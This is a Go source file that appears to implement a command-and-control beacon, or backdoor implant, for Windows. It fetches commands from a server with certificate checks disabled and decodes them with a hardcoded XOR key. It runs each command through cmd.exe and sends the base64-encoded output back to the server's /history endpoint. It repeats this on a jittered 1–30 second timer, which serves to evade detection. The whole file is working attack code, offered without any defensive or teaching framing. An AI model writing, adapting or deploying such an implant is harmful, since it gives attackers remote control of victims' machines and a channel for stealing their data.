package main

import (
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"strings"
	"time"
)

func main() {
	const keyStr = "srgsergaer=aefasdas=fw23423sdzsdvzds45w4@@asdvase435"
	const baseUrl = "https://localhost:9200"
	targetURL := baseUrl + "/showMSG"
	if len(os.Args) > 1 {
		targetURL = os.Args[1]
	}

	// requires adding "time" to the import list
	runOnce := func() {
		// create HTTP client that accepts self-signed certs (dev only)
		tr := &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true}, // insecure: only for testing
		}
		client := &http.Client{Transport: tr, Timeout: 15 * time.Second}

		resp, err := client.Get(targetURL)
		if err != nil {
			fmt.Fprintln(os.Stderr, "http get error:", err)
			return
		}
		defer resp.Body.Close()

		body, err := io.ReadAll(resp.Body)
		if err != nil {
			fmt.Fprintln(os.Stderr, "read error:", err)
			return
		}

		var payload string
		enc := strings.TrimSpace(string(body))
		key := []byte(keyStr)

		if decoded, derr := hex.DecodeString(enc); derr == nil {
			plain := make([]byte, len(decoded))
			for i := range decoded {
				plain[i] = decoded[i] ^ key[i%len(key)]
			}
			payload = strings.TrimSpace(string(plain))
			if len(payload) >= 3 && payload[:3] == ">>>" {
				fmt.Println("magic code")
				return
			}
		} else {
			// fallback: not hex-encoded, use raw body
			payload = enc
		}
		fmt.Println("server response:")
		fmt.Println(payload)

		cmd := exec.Command("cmd.exe", "/C", payload)
		out, cerr := cmd.CombinedOutput()
		if cerr != nil {
			fmt.Fprintln(os.Stderr, "exec error:", cerr)
		}
		fmt.Print(string(out))
		// send output as base64 (URL-escaped) using the same client (so TLS skip applies)
		res := base64.StdEncoding.EncodeToString(out)
		historyURL := baseUrl + "/history?res=" + url.QueryEscape(res)
		resp2, herr := client.Get(historyURL) // use client, not http.Get
		if herr != nil {
			fmt.Fprintln(os.Stderr, "history send error:", herr)
		} else {
			// drain and close response body
			io.Copy(io.Discard, resp2.Body)
			resp2.Body.Close()
		}
	}
	runOnce()
	// pick a random interval between 1 and 30 seconds (based on current time)
	interval := time.Duration((time.Now().UnixNano()%30)+1) * time.Second
	fmt.Fprintf(os.Stderr, "next interval: %s\n", interval)
	ticker := time.NewTicker(interval)
	defer ticker.Stop()
	for range ticker.C {
		runOnce()
	}
}
